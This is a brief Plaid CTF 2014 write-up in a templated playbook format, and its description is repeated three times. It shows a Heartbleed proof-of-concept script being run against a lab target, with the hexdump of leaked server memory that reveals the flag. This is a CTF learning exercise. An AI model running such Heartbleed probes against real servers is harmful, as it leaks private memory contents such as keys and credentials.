# Plaid CTF 2014: Heartbleed

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-EA6005C5404703CB`
> Repository: ctfs/write-ups-2014
> Original path: plaid-ctf-2014/heartbleed/README.md
> Source: https://github.com/ctfs/write-ups-2014/blob/b02bcbb2737907dd0aa39c5d4df1d1e270958f54/plaid-ctf-2014/heartbleed/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Plaid CTF 2014
**Difficulty:** 

## Description

The challenge name makes it pretty clear that the server is vulnerable to the the Heartbleed bug. Let’s use the famous Heartbleed proof of concept script and see what kind of data the server leaks: The flag is <REDACTED_FLAG>.

## Concept

The challenge name makes it pretty clear that the server is vulnerable to the the Heartbleed bug. Let’s use the famous Heartbleed proof of concept script and see what kind of data the server leaks: The flag is <REDACTED_FLAG>.

## Objective

Reproduce the documented solution for Plaid CTF 2014: Heartbleed and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Write-up

## Phases

### analysis: Write-up

The challenge name makes it pretty clear that the server is vulnerable to the the Heartbleed bug. Let’s use the famous Heartbleed proof of concept script and see what kind of data the server leaks: The flag is <REDACTED_FLAG>.

```bash
./heartbleed.py -p 45373 {target_ip}
Connecting...
Sending Client Hello...
Waiting for Server Hello...
 ... received message: type = 22, ver = 0302, length = 66
 ... received message: type = 22, ver = 0302, length = 837
 ... received message: type = 22, ver = 0302, length = 331
 ... received message: type = 22, ver = 0302, length = 4
Sending heartbeat request...
 ... received message: type = 24, ver = 0302, length = 16384
Received heartbeat response:
	0000: 02 40 00 66 6C 61 67 7B 68 65 79 5F 67 75 69 73  .@.<REDACTED_FLAG>.<REDACTED_FLAG>.fla
	0050: 67 7B 68 65 79 5F 67 75 69 73 65 5F 77 65 5F 6D  g{hey_guise_we_m
	0060: 61 64 65 5F 61 5F 68 65 61 72 74 62 6C 65 65 64  ade_a_heartbleed
	0070: 7D 00 66 6C 61 67 7B 68 65 79 5F 67 75 69 73 65  }.<REDACTED_FLAG>.<REDACTED_FLAG>
	00a0: 67 75 69 73 65 5F 77 65 5F 6D 61 64 65 5F 61 5F  guise_we_made_a_
	…
	3fc0: 66 6C 61 67 7B 68 65 79 5F 67 75 69 73 65 5F 77  <REDACTED_FLAG>.<REDACTED_FLAG>
	3ff0: 69 73 65 5F 77 65 5F 6D 61 64 65 5F 61 5F 68 65  ise_we_made_a_he

WARNING: server returned more data than it should; server is vulnerable!
```

## Source

- Repository: `ctfs/write-ups-2014`
- Path: `plaid-ctf-2014/heartbleed/README.md`
- Commit: `b02bcbb2737907dd0aa39c5d4df1d1e270958f54`
- URL: https://github.com/ctfs/write-ups-2014/blob/b02bcbb2737907dd0aa39c5d4df1d1e270958f54/plaid-ctf-2014/heartbleed/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
